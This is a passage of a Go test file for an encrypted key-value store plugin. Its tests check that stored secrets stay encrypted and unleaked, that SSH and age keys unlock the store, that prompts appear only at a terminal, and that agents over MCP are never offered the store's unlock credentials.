	promptNewPassphrase = func() (string, string, error) { asked++; return answer, answer, nil }
	canPrompt = func(req plugin.Request) bool { return req.Surface() == plugin.SurfaceCLI }
	t.Cleanup(func() {
		promptPassphrase, promptNewPassphrase, canPrompt, prompted = origPrompt, origNew, origCan, ""
	})
	prompted = ""
	return &asked
}

// A prompt is for a person at a terminal. An MCP request has no terminal at
// the other end and must get the coded refusal, not a process blocked
// forever on a read nobody will answer.
func TestOnlyTheCLIMayPrompt(t *testing.T) {
	setup(t)
	asked := stubPrompt(t, "typed-at-the-prompt")

	for _, surface := range []plugin.Surface{plugin.SurfaceMCP, plugin.SurfaceTUI, plugin.SurfaceUnknown} {
		r := plugin.NewRequest(nil, false, false).WithSurface(surface)
		if _, verr := resolvePassphrase(r); verr == nil {
			t.Errorf("%s: resolved a passphrase from nowhere", surface)
		}
	}
	if *asked != 0 {
		t.Errorf("prompted %d times from non-CLI surfaces", *asked)
	}
}

// One command, one prompt: kv set both reads and rewrites the store, and
// being asked for the same passphrase twice in a row reads as a failure.
func TestPromptedPassphraseIsAskedOnce(t *testing.T) {
	setup(t)
	asked := stubPrompt(t, "typed-at-the-prompt")

	cli := plugin.NewRequest(map[string]any{"key": "k", "value": "v"}, false, false).
		WithSurface(plugin.SurfaceCLI)
	if _, err := runSet(context.Background(), cli); err != nil {
		t.Fatal(err)
	}
	if *asked != 1 {
		t.Errorf("kv set asked for the passphrase %d times, want 1", *asked)
	}
	// And the value really was encrypted under what was typed.
	v, err := runGet(context.Background(), req(map[string]any{
		"key": "k", "passphrase": "typed-at-the-prompt",
	}, false))
	if err != nil {
		t.Fatal(err)
	}
	if v.(view.Text).Body != "v" {
		t.Errorf("value = %v", v)
	}
}

// --- Store is actually encrypted on disk ------------------------------------

// TestStoreFileIsNotPlaintext is the property that justifies the whole
// plugin: whatever we write to disk must not contain the secret in the
// clear, even if the store's internal JSON shape or key names leaked.
func TestStoreFileIsNotPlaintext(t *testing.T) {
	dir := setup(t)
	text(t, runSet, map[string]any{
		"key": "my-unique-key-name", "value": "my-unique-secret-value",
		"description": "my-unique-description",
	}, false)

	raw, err := os.ReadFile(filepath.Join(dir, storeFile))
	if err != nil {
		t.Fatal(err)
	}
	for _, secret := range []string{"my-unique-secret-value", "my-unique-key-name", "my-unique-description"} {
		if strings.Contains(string(raw), secret) {
			t.Fatalf("store file contains %q in the clear", secret)
		}
	}
	if !strings.HasPrefix(string(raw), "age-encryption.org/") {
		t.Errorf("store file does not look age-encrypted: %q", string(raw[:min(40, len(raw))]))
	}
	info, err := os.Stat(filepath.Join(dir, storeFile))
	if err != nil {
		t.Fatal(err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("store mode = %v, want 0600", perm)
	}
}

func TestSetNoValueIsCoded(t *testing.T) {
	setup(t)
	_, err := runSet(context.Background(), req(map[string]any{"key": "x"}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.set.novalue" {
		t.Errorf("want kv.set.novalue, got %+v", ve)
	}
}

func TestSetUnreadableFileIsCoded(t *testing.T) {
	setup(t)
	_, err := runSet(context.Background(), req(map[string]any{"key": "x", "file": "/no/such/file"}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.file.unreadable" || ve.Message != "no such path: /no/such/file" ||
		!strings.HasPrefix(ve.Hint, "check its spelling") {
		t.Errorf("want kv.file.unreadable saying the path is none, got %+v", ve)
	}
}

// An empty store is friendly to a person and still a table to a parser. It
// answered with a sentence every format carried: `-o json | jq '.rows[]'` met
// a text view, and -o csv refused one and exited 2. The sentence rides on the
// table for the screen alone.
func TestListEmptyStoreIsFriendly(t *testing.T) {
	setup(t)
	for name, values := range map[string]map[string]any{"list": nil, "removed": {"removed": true}} {
		v, err := runList(context.Background(), req(values, false))
		if err != nil {
			t.Fatal(err)
		}
		tbl, ok := v.(view.Table)
		if !ok || len(tbl.Rows) != 0 || tbl.Empty == "" {
			t.Fatalf("%s: empty list = %#v, want a table with no rows and a sentence for a screen", name, v)
		}
		var out bytes.Buffer
		if err := cli.Render(&out, v, cli.Options{Format: cli.CSV}); err != nil {
			t.Fatalf("%s: csv: %v", name, err)
		}
		if header := strings.TrimSpace(out.String()); !strings.HasPrefix(header, "Key,Kind,Size,Description,") || strings.Contains(header, "\n") {
			t.Errorf("%s: csv = %q, want the header row alone", name, out.String())
		}
	}
	v, _ := runList(context.Background(), req(nil, false))
	if !strings.Contains(v.(view.Table).Empty, "No keys stored yet") {
		t.Errorf("empty list = %v", v)
	}
}

// --- SSH-key encryption -----------------------------------------------------

// writeSSHKeypair writes an ed25519 keypair in the formats ssh-keygen would.
func writeSSHKeypair(t *testing.T, dir, name string) (private, public string) {
	t.Helper()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	block, err := ssh.MarshalPrivateKey(priv, "")
	if err != nil {
		t.Fatal(err)
	}
	private = filepath.Join(dir, name)
	if err := os.WriteFile(private, pem.EncodeToMemory(block), 0o600); err != nil {
		t.Fatal(err)
	}
	sshPub, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatal(err)
	}
	public = private + ".pub"
	line := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(sshPub))) + " " + name + "@test\n"
	if err := os.WriteFile(public, []byte(line), 0o644); err != nil {
		t.Fatal(err)
	}
	return private, public
}

// A store made with `kv init --generate` is locked to an age key whose private
// half is the file beside the config, not the SSH key the refusal used to send a
// reader to. The person who meets it restored a backup of the data directory on
// another machine, and the hint says where the key is looked for and that the
// backup needs it too: to a person, as a path they can open; to an agent, never.
func TestAGeneratedStoreWithoutItsKeyNamesWhereTheKeyIsLookedFor(t *testing.T) {
	setup(t)
	text(t, runInit, map[string]any{"generate": true}, false)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)
	keyPath := defaultIdentity()
	if err := os.Remove(keyPath); err != nil {
		t.Fatal(err)
	}

	refusal := func(sf plugin.Surface) *view.Error {
		t.Helper()
		_, err := runGet(context.Background(), req(map[string]any{"key": "token"}, false).WithSurface(sf))
		verr := view.AsError(err, "z")
		if verr.Code != "kv.identity.required" {
			t.Fatalf("%s: a generated store opened without its key, or refused as %+v", sf, verr)
		}
		return verr
	}
	for _, sf := range []plugin.Surface{plugin.SurfaceCLI, plugin.SurfaceTUI} {
		hint := refusal(sf).Hint
		for _, want := range []string{keyPath, "backup", "private key of one of its recipients", "lists who can read it"} {
			if !strings.Contains(hint, want) {
				t.Errorf("%s: the hint does not say %q: %s", sf, want, hint)
			}
		}
		if strings.Contains(hint, "id_ed25519") {
			t.Errorf("%s: a store locked to an age key is sent to an SSH key: %s", sf, hint)
		}
	}
	// An agent is told the operator's variable and no path: the one place a
	// filesystem path in a refusal would be a path the agent did not have.
	agent := refusal(plugin.SurfaceMCP).Hint
	if strings.Contains(agent, filepath.Dir(keyPath)) || strings.Contains(agent, "id_ed25519") ||
		!strings.Contains(agent, "ask the operator to set "+identityEnv) {
		t.Errorf("the refusal over MCP names a path, or not the variable: %s", agent)
	}

	// A profile's credential is read from the environment and the key file, with
	// no flag to give, so the host's reader names the variable and the same path.
	_, verr := RevealAs(plugin.SurfaceCLI)("token")
	if verr == nil || verr.Code != "kv.identity.required" || strings.Contains(verr.Hint, "--identity") ||
		!strings.Contains(verr.Hint, "set "+identityEnv+" to the private key") || !strings.Contains(verr.Hint, keyPath) {
		t.Errorf("a person's profile read of a generated store: %+v", verr)
	}
	// The default reader is the one safe to hand to either side: no path.
	if _, verr := Reveal("token"); verr == nil || strings.Contains(verr.Hint, filepath.Dir(keyPath)) ||
		!strings.Contains(verr.Hint, "ask the operator to set "+identityEnv) {
		t.Errorf("the default reader of a generated store: %+v", verr)
	}
}

// A store locked to an SSH key is still sent to the SSH key, which is the one
// the person already owns and backs up with the rest of ~/.ssh.
func TestAnSSHStoreWithoutItsKeyIsStillSentToTheSSHKey(t *testing.T) {
	setup(t)
	private, public := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runSet, map[string]any{"key": "first", "value": "x"}, false)
	text(t, runRekey, map[string]any{"only": true, "recipient": []string{public}, "identity": private}, false)

	_, err := runGet(context.Background(), req(map[string]any{"key": "first"}, false).WithSurface(plugin.SurfaceCLI))
	verr := view.AsError(err, "z")
	if verr.Code != "kv.identity.required" || !strings.Contains(verr.Hint, "e.g. ~/.ssh/id_ed25519") ||
		strings.Contains(verr.Hint, "kv init --generate") {
		t.Errorf("a store locked to an SSH key: %+v", verr)
	}
}

// The whole point of key mode: a store you unlock with the SSH key you
// already own and already back up, instead of one more passphrase.
func TestSSHKeyEncryptionRoundTrip(t *testing.T) {
	setup(t)
	keys := t.TempDir()
	private, _ := writeSSHKeypair(t, keys, "id_ed25519")

	// Start passphrase-encrypted, then switch the lock over to the key.
	text(t, runSet, map[string]any{"key": "first", "value": "before-migration"}, false)
	text(t, runRekey, map[string]any{
		"only": true, "recipient": []string{private + ".pub"}, "identity": private,
	}, false)
	text(t, runSet, map[string]any{
		"key": "token", "value": "key-encrypted-secret", "identity": private,
	}, false)

	// The passphrase no longer opens it; the key does.
	_, err := runGet(context.Background(), req(map[string]any{"key": "token"}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.identity.required" || ve.Hint == "" {
		t.Errorf("passphrase should no longer work: %+v", ve)
	}
	v, err := runGet(context.Background(), req(map[string]any{"key": "token", "identity": private}, false))
	if err != nil {
		t.Fatal(err)
	}
	if v.(view.Text).Body != "key-encrypted-secret" {
		t.Errorf("value via ssh key = %v", v)
	}
	// Re-keying must carry the existing entries across, not start fresh.
	v, err = runGet(context.Background(), req(map[string]any{"key": "first", "identity": private}, false))
	if err != nil {
		t.Fatal(err)
	}
	if v.(view.Text).Body != "before-migration" {
		t.Errorf("pre-migration entry = %v", v)
	}
}

// A regression test for a real bug review caught:
// parseIdentities used to read only the first AGE-SECRET-KEY- line of an
// identity file, silently ignoring every key after it — even though age's
// own convention (age-keygen >> identities.txt) is to accumulate several
// keys in one file. A store actually protected by the second key reported
// kv.wrongkey/a lockout refusal with the correct key sitting right there.
func TestMultiKeyIdentityFileUsesEveryKeyNotJustTheFirst(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "first", "value": "before-migration"}, false)

	decoy, err := generateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	real, err := generateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	multi := filepath.Join(t.TempDir(), "identities.txt")
	body := decoy.String() + "\n" + real.String() + "\n"
	if err := os.WriteFile(multi, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	// Lock the store to the second key in the file. Before the fix,
	// heldHere (via parseIdentities) only ever saw the decoy's public half,
	// so this would be refused as a lockout even though the real key is
	// right there in the same file.
	text(t, runRekey, map[string]any{
		"only": true, "recipient": []string{real.Recipient().String()}, "identity": multi,
	}, false)

	// Before the fix, readKeys only tried the decoy identity and reported
	// kv.wrongkey with the real key present in the same file.
	v, err := runGet(context.Background(), req(map[string]any{"key": "first", "identity": multi}, false))
	if err != nil {
		t.Fatalf("could not read with the second key in a multi-key identity file: %v", err)
	}
	if v.(view.Text).Body != "before-migration" {
		t.Errorf("got %v", v)
	}
}

// A regression test for a real bug review caught:
// parseRecipient's fallback error echoed up to 32 characters of whatever
// the caller supplied, including a mistakenly pasted private key — an
// AGE-SECRET-KEY-1... string is unambiguously secret material, and none of
// it belongs in an error message that reaches the terminal, shell history,
// or a log capturing command output.
func TestParseRecipientNeverEchoesAPastedPrivateKey(t *testing.T) {
	id, err := generateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	_, _, perr := parseRecipient(id.String())
	if perr == nil {
		t.Fatal("expected an error: a private key is not a valid recipient")
	}
	if strings.Contains(perr.Error(), "AGE-SECRET-KEY-") {
		t.Errorf("private key material leaked into the error: %v", perr)
	}

	// The same guard applies to a stored kv.recipients entry, which has its
	// own independent echo point in recipientsFor's wrapping error.
	_, verr := recipientsFor([]string{id.String()})
	if verr == nil {
		t.Fatal("expected an error")
	}
	if strings.Contains(verr.Error(), "AGE-SECRET-KEY-") {
		t.Errorf("private key material leaked into the error: %v", verr)
	}

	// A genuinely garbage (non-secret) recipient is still shown, truncated,
	// so a real typo stays debuggable.
	_, _, perr = parseRecipient("not-a-key-at-all")
	if perr == nil || !strings.Contains(perr.Error(), "not-a-key-at-all") {
		t.Errorf("ordinary garbage should still be echoed for debugging: %v", perr)
	}
}

// A gap named rather than fixed alongside the rest of that review:
// publicHalf's other branch — a --recipient path whose own content is a raw
// age identity, not one kv generated itself — derives the recipient
// directly from the identity's public half (age.ParseX25519Identity) rather
// than falling through to the .pub-sibling lookup, exactly as kv.rekey's
// own --recipient help text documents ("a path to one — including a private
// key, whose public half is all that is read"). Deliberately no .pub file
// beside it: that is what proves this branch ran rather than the sibling
// lookup one line below it in publicHalf.
func TestParseRecipientDerivesTheRecipientFromAPathToARawAgeIdentity(t *testing.T) {
	id, err := generateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "identity")
	if err := os.WriteFile(path, []byte(id.String()+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	r, spec, perr := parseRecipient(path)
	if perr != nil {
		t.Fatalf("parseRecipient(%q): %v", path, perr)
	}
	want := id.Recipient().String()
	if spec != want {
		t.Errorf("spec = %q, want the derived recipient %q", spec, want)
	}
	if r.(interface{ String() string }).String() != want {
		t.Errorf("recipient = %v, want %q", r, want)
	}
}

// Handing the store to someone else must never hand it away from yourself.
func TestRekeyRefusesToLockYouOut(t *testing.T) {
	setup(t)
	_, public := writeSSHKeypair(t, t.TempDir(), "colleague")
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)

	_, err := runRekey(context.Background(), req(map[string]any{
		"only": true, "recipient": []string{public},
	}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.rekey.lockout" || ve.Hint == "" {
		t.Errorf("want kv.rekey.lockout with hint, got %+v", ve)
	}
	// …and the store is untouched: still openable with the passphrase.
	if _, err := runList(context.Background(), req(nil, false)); err != nil {
		t.Errorf("refusing the re-key changed something: %v", err)
	}
}

func TestWrongIdentityIsCoded(t *testing.T) {
	setup(t)
	keys := t.TempDir()
	mine, _ := writeSSHKeypair(t, keys, "mine")
	theirs, _ := writeSSHKeypair(t, keys, "theirs")

	text(t, runSet, map[string]any{"key": "k", "value": "v", "identity": mine}, false)

	_, err := runGet(context.Background(), req(map[string]any{"key": "k", "identity": theirs}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.wrongkey" || ve.Hint == "" {
		t.Errorf("want kv.wrongkey with hint, got %+v", ve)
	}
}

// The migration command `kv recipients` prints for a passphrase store has to
// actually work: --recipient reads either a public or a private key file,
// but only the private one also proves the caller holds it — the guard
// naming a .pub alone would refuse, unable to tell it apart from handing the
// store to a stranger.
func TestSuggestedMigrationCommandActuallyWorks(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cret"}, false)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")

	body := recipientsEmpty(t)
	if !strings.Contains(body, "--recipient") {
		t.Fatalf("no migration hint: %q", body)
	}

	if _, err := runRekey(context.Background(), req(map[string]any{
		"only": true, "recipient": []string{private},
	}, false)); err != nil {
		t.Fatalf("the suggested command was refused: %v", err)
	}
	v, err := runGet(context.Background(), req(map[string]any{"key": "token", "identity": private}, false))
	if err != nil || v.(view.Text).Body != "s3cret" {
		t.Errorf("the key it switched to does not open the store: %v %v", v, err)
	}
}

// `kv recipients` on a machine that has never run `kv set` answered "The
// store is encrypted with a passphrase, not keys." — a flat statement about
// a file that does not exist — and then offered two commands to switch the
// lock, both of which `kv rekey` refuses with kv.rekey.nostore. Three
// commands deep before anything said the store had never been created, and
// the first two read like a working system.
//
// `kv status` and `kv rekey` both already knew this state by name. It is the
// same question — what is this store locked with — reaching three capabilities
// and getting two true answers and one invention.
func TestRecipientsSaysWhenThereIsNoStoreToRead(t *testing.T) {
	setup(t)
	body := recipientsEmpty(t)
	if !strings.Contains(strings.ToLower(body), "no store yet") {
		t.Errorf("recipients with no store on disk reads:\n%s", body)
	}
	// The dead end itself: every command printed here has to be one that
	// works from this state, and rekey is not.
	if strings.Contains(body, "kv rekey") {
		t.Errorf("recipients sends the reader to `kv rekey`, which answers kv.rekey.nostore:\n%s", body)
	}
}

// A store that exists and is locked with a passphrase: no recipients to
// list, and the answer names the lock it does have.
//
// The store is created first on purpose. This assertion used to run with
// nothing on disk at all, which made it a test of the missing-store case
// wearing this one's name — and it is what kept the invented sentence above
// looking correct for as long as it did.
func TestRecipientsNamesThePassphraseLockWhenThereAreNoKeys(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "first", "value": "v"}, false)
	if body := recipientsEmpty(t); !strings.Contains(body, "passphrase") {
		t.Errorf("a store locked with a passphrase reads:\n%s", body)
	}
}

// recipientsEmpty is what kv.recipients tells a person when no key can
// read the store, failing unless it answered with the recipients table and
// no rows.
//
// It answered with a Text view holding the sentence instead, which every
// format carried: `rta kv recipients -o json | jq '.rows[]'` met a view
// with no rows on exactly the stores that have none.
func recipientsEmpty(t *testing.T) string {
	t.Helper()
	tbl := table(t, runRecipients, nil)
	if len(tbl.Rows) != 0 || len(tbl.Columns) != 3 || tbl.Empty == "" {
		t.Fatalf("recipients = %#v, want the table with no rows and a sentence beside it", tbl)
	}
	return tbl.Empty
}

func TestRecipientsListsWhoCanRead(t *testing.T) {
	setup(t)
	keys := t.TempDir()
	private, _ := writeSSHKeypair(t, keys, "id_ed25519")
	text(t, runSet, map[string]any{"key": "k", "value": "v", "identity": private}, false)

	tbl := table(t, runRecipients, nil)
	if len(tbl.Rows) != 1 {
		t.Fatalf("recipients = %v", tbl.Rows)
	}
	if tbl.Rows[0][0] != "ssh-ed25519" || tbl.Rows[0][2] != "id_ed25519@test" {
		t.Errorf("recipient row = %v", tbl.Rows[0])
	}
}

func TestBadRecipientIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)
	_, err := runRekey(context.Background(), req(map[string]any{
		"recipient": []string{"definitely not a key"},
	}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.recipient.invalid" || ve.Hint == "" {
		t.Errorf("want kv.recipient.invalid with hint, got %+v", ve)
	}
}

func TestUnreadableIdentityIsCoded(t *testing.T) {
	setup(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runSet, map[string]any{"key": "k", "value": "v", "identity": private}, false)

	_, err := runList(context.Background(), req(map[string]any{"identity": "/no/such/key"}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.identity.unreadable" || ve.Hint == "" {
		t.Errorf("want kv.identity.unreadable with hint, got %+v", ve)
	}
}

// A key named twice — once as a file, once derived from --identity — is one
// recipient, not two.
func TestRecipientDeduplicatesTheSameKey(t *testing.T) {
	setup(t)
	private, public := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runInit, map[string]any{"identity": private, "recipient": []string{public}}, false)
	// …and naming it again as a recipient must not record it twice.
	text(t, runRekey, map[string]any{"identity": private, "recipient": []string{public}}, false)

	tbl := table(t, runRecipients, nil)
	if len(tbl.Rows) != 1 {
		t.Errorf("recipients = %v, want one entry for one key", tbl.Rows)
	}
}

// The store's own credentials must never be advertised to an agent: an MCP
// server is unlocked by its operator's environment, not by asking the model.
func TestUnlockFieldsAreLocal(t *testing.T) {
	for _, c := range Plugin().Capabilities {
		for _, f := range c.Inputs {
			switch f.Name {
			case "passphrase", "identity":
				if !f.Local {
					t.Errorf("%s: %q must be Local — it unlocks the store", c.ID, f.Name)
				}
			case "value":
				// The payload is not a credential to the store: an agent
				// storing a token it just minted is a legitimate call.
				if f.Local {
					t.Errorf("%s: %q is the payload, not a credential", c.ID, f.Name)
				}
			}
		}
	}
}

func TestIdentityFromEnv(t *testing.T) {
	setup(t)
	private, public := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runSet, map[string]any{
		"key": "k", "value": "v", "identity": private, "recipient": []string{public},
	}, false)

	// No --identity anywhere: the environment is how a server is given one.
	t.Setenv(identityEnv, private)
	v, err := runGet(context.Background(), plugin.NewRequest(map[string]any{"key": "k"}, false, false))
	if err != nil {
		t.Fatal(err)
	}
	if v.(view.Text).Body != "v" {
		t.Errorf("get via %s = %v", identityEnv, v)
	}
}

// kv.status is the one capability that must work whatever state the store is
// in — it is what the dashboard shows, five seconds at a time, on a machine
// whose passphrase nobody has typed.
func TestStatusWithNoStore(t *testing.T) {
	setup(t)
	v, err := runStatus(context.Background(), plugin.NewRequest(nil, false, false))
	if err != nil {
		t.Fatalf("status on a fresh machine must not error: %v", err)
	}
	kv, ok := v.(view.KeyValue)
	if !ok {
		t.Fatalf("status = %s", view.TypeOf(v))
	}
	if got := pairValue(kv, "state"); !strings.Contains(got, "no store yet") {
		t.Errorf("state = %q", got)
	}
}

func TestStatusReportsHowTheStoreIsLocked(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)

	v, err := runStatus(context.Background(), req(nil, false))
	if err != nil {
		t.Fatal(err)
	}
	kv := v.(view.KeyValue)
	if got := pairValue(kv, "locked with"); got != "a passphrase" {
		t.Errorf("locked with = %q", got)
	}
	if got := pairValue(kv, "size"); got == "" {
		t.Error("status should say how big the store is")
	}
	// Status reads metadata, never contents: no part of a secret may appear.
	for _, p := range kv.Pairs {
		if strings.Contains(p.Value, "s3cr3t") {
			t.Fatalf("status leaked a stored value: %+v", p)
		}
	}
}

// pairValue reads one key out of a KeyValue view.
func pairValue(kv view.KeyValue, key string) string {
	for _, p := range kv.Pairs {
		if p.Key == key {
			return p.Value
		}
	}
	return ""
}

// The detail page for a key must never become a way to read it.
func TestShowNeverRevealsTheValue(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{
		"key": "token", "value": "s3cr3t", "description": "staging API",
	}, false)

	v, err := runShow(context.Background(), req(map[string]any{"key": "token"}, false))
	if err != nil {
		t.Fatal(err)
	}
	kv, ok := v.(view.KeyValue)
	if !ok {
		t.Fatalf("show = %s", view.TypeOf(v))
	}
	for _, p := range kv.Pairs {
		if strings.Contains(p.Value, "s3cr3t") {
			t.Fatalf("kv.show leaked the value: %+v", p)
		}
	}
	if pairValue(kv, "description") != "staging API" {
		t.Errorf("description = %q", pairValue(kv, "description"))
	}
	if pairValue(kv, "size") == "" {
		t.Error("size is what tells you a token is a token without telling you which one")
	}
}

func TestShowUnknownKeyIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "token", "value": "v"}, false)
	if _, err := runShow(context.Background(), req(map[string]any{"key": "nope"}, false)); err == nil {
		t.Error("showing a key that does not exist was accepted")
	}
}

// --- Setting the lock once --------------------------------------------------

// setupWithConfig isolates both the store and the config dir, since the
// generated identity lives beside the config on purpose.
func setupWithConfig(t *testing.T) (dataDir, configDir string) {
	t.Helper()
	dataDir = setup(t)
	return dataDir, filepath.Dir(os.Getenv("RTA_CONFIG"))
}

// The whole point: set the lock once, then never mention it again.
func TestInitGeneratesAKeyAndNeedsNoFlagsAfterwards(t *testing.T) {
	_, configDir := setupWithConfig(t)

	body := text(t, runInit, map[string]any{"generate": true}, false)
	if !strings.Contains(body, "back it up") {
		t.Errorf("init should say the key is unrecoverable: %q", body)
	}
	keyPath := filepath.Join(configDir, "kv.identity")
	info, err := os.Stat(keyPath)
	if err != nil {
		t.Fatalf("no key generated: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Errorf("key mode = %v, want 0600", info.Mode().Perm())
	}

	// No identity, no passphrase, no flags — and it works.
	bare := func(values map[string]any) plugin.Request {
		return plugin.NewRequest(values, false, false)
	}
	if _, err := runSet(context.Background(), bare(map[string]any{"key": "token", "value": "s3cr3t"})); err != nil {
		t.Fatalf("set after init: %v", err)
	}
	v, err := runGet(context.Background(), bare(map[string]any{"key": "token"}))
	if err != nil {
		t.Fatalf("get after init: %v", err)
	}
	if v.(view.Text).Body != "s3cr3t" {
		t.Errorf("value = %v", v)
	}
}

// The key must not live beside the ciphertext: a copy of the data directory
// should be an encrypted store and nothing else.
func TestGeneratedKeyIsNotStoredNextToTheStore(t *testing.T) {
	dataDir, configDir := setupWithConfig(t)
	text(t, runInit, map[string]any{"generate": true}, false)

	entries, err := os.ReadDir(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		if strings.Contains(e.Name(), "identity") {
			t.Errorf("private key %q sits in the data dir", e.Name())
		}
	}
	if _, err := os.Stat(filepath.Join(configDir, "kv.identity")); err != nil {
		t.Errorf("key is not beside the config: %v", err)
	}
}

// Naming an identity and no recipient is how somebody says "lock this with my
// key". Answering with "no passphrase provided" asks for the very thing they
// were avoiding.
func TestIdentityAloneLocksTheStoreToThatKey(t *testing.T) {
	setupWithConfig(t)
	keys := t.TempDir()
	private, _ := writeSSHKeypair(t, keys, "id_ed25519")

	bare := func(values map[string]any) plugin.Request {
		return plugin.NewRequest(values, false, false)
	}
	if _, err := runSet(context.Background(), bare(map[string]any{
		"key": "token", "value": "s3cr3t", "identity": private,
	})); err != nil {
		t.Fatalf("set with an identity and no recipient: %v", err)
	}
	specs, verr := loadRecipients()
	if verr != nil || len(specs) != 1 {
		t.Fatalf("recipients = %v (%v)", specs, verr)
	}
	v, err := runGet(context.Background(), bare(map[string]any{"key": "token", "identity": private}))
	if err != nil {
		t.Fatal(err)
	}
	if v.(view.Text).Body != "s3cr3t" {
		t.Errorf("value = %v", v)
	}
}

// Re-initialising would write a recipients file describing a store none of
// those recipients can open.
func TestInitRefusesAnExistingStore(t *testing.T) {
	setupWithConfig(t)
	text(t, runSet, map[string]any{"key": "token", "value": "v"}, false)

	_, err := runInit(context.Background(), req(map[string]any{"generate": true}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.init.exists" {
		t.Fatalf("err = %+v, want a refusal", ve)
	}
}

// A generated key must never be silently replaced: that would lock the store
// against itself.
func TestGenerateNeverClobbersAKey(t *testing.T) {
	_, configDir := setupWithConfig(t)
	path := filepath.Join(configDir, "kv.identity")
	if err := os.WriteFile(path, []byte("AGE-SECRET-KEY-EXISTING\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, verr := generateIdentity(plugin.SurfaceCLI, path); verr == nil {
		t.Fatal("an existing key was overwritten")
	}
	data, _ := os.ReadFile(path)
	if !strings.Contains(string(data), "EXISTING") {
		t.Error("the existing key did not survive")
	}
}

func TestInitNeedsToBeToldSomething(t *testing.T) {
	setupWithConfig(t)
	_, err := runInit(context.Background(), plugin.NewRequest(nil, false, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.init.nokey" || ve.Hint == "" {
		t.Errorf("err = %+v", ve)
	}
}

// writeLockedSSHKey writes a passphrase-protected ed25519 key.
func writeLockedSSHKey(t *testing.T, dir, name, passphrase string) string {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, lockedSSHKey(t, passphrase), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

// lockedKeys holds what lockedSSHKey made, by passphrase.
var lockedKeys = struct {
	sync.Mutex
	pem map[string][]byte
}{pem: map[string][]byte{}}

// lockedSSHKey is a passphrase-protected ed25519 key in the format ssh-keygen
// writes, made the first time a passphrase is asked for and handed to every
// later test that asks with the same one.
//
// x/crypto/ssh protects a key with sixteen rounds of bcrypt_pbkdf, a count it
// fixes, and opening the key runs them again. Under the race detector each
// run took more than a second on a laptop, and nearly half of what this
// package's race pass spent went on making and opening locked keys, a new one
// in every test that wanted one. The opening is what those tests are about;
// the making is not. No test needs its locked key to be new, only locked, and
// none needs two that share a passphrase.
func lockedSSHKey(t *testing.T, passphrase string) []byte {
	t.Helper()
	lockedKeys.Lock()
	defer lockedKeys.Unlock()
	if data, ok := lockedKeys.pem[passphrase]; ok {
		return data
	}
	_, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	block, err := ssh.MarshalPrivateKeyWithPassphrase(priv, "", []byte(passphrase))
	if err != nil {
		t.Fatal(err)
	}
	data := pem.EncodeToMemory(block)
	lockedKeys.pem[passphrase] = data
	return data
}

// stubKeyPrompt makes the key prompt reachable and counts how often it is
// used, answering differently on each attempt.
func stubKeyPrompt(t *testing.T, answers ...string) *int {
	t.Helper()
	asked := 0
	origPrompt, origCan := promptKeyPassphrase, canPrompt
	promptKeyPassphrase = func(string) (string, error) {
		answer := ""
		if asked < len(answers) {
			answer = answers[asked]
		}
		asked++
		return answer, nil
	}
	canPrompt = func(req plugin.Request) bool { return req.Surface() == plugin.SurfaceCLI }
	t.Cleanup(func() {
		promptKeyPassphrase, canPrompt = origPrompt, origCan
		keyPassphrases = map[string]string{}
	})
	keyPassphrases = map[string]string{}
	return &asked
}

func cliReq(values map[string]any) plugin.Request {
	return plugin.NewRequest(values, false, false).WithSurface(plugin.SurfaceCLI)
}

// ssh-agent cannot decrypt, so a locked key leaves exactly one way forward:
// ask the person who is standing there, the way ssh itself does.
func TestLockedKeyAsksForItsPassphrase(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "correct horse")
	asked := stubKeyPrompt(t, "correct horse")

	if _, err := runSet(context.Background(), cliReq(map[string]any{
		"key": "token", "value": "s3cr3t", "identity": path,
	})); err != nil {
		t.Fatalf("set with a locked key: %v", err)
	}
	v, err := runGet(context.Background(), cliReq(map[string]any{"key": "token", "identity": path}))
	if err != nil {
		t.Fatalf("get with a locked key: %v", err)
	}
	if v.(view.Text).Body != "s3cr3t" {
		t.Errorf("value = %v", v)
	}
	if *asked == 0 {
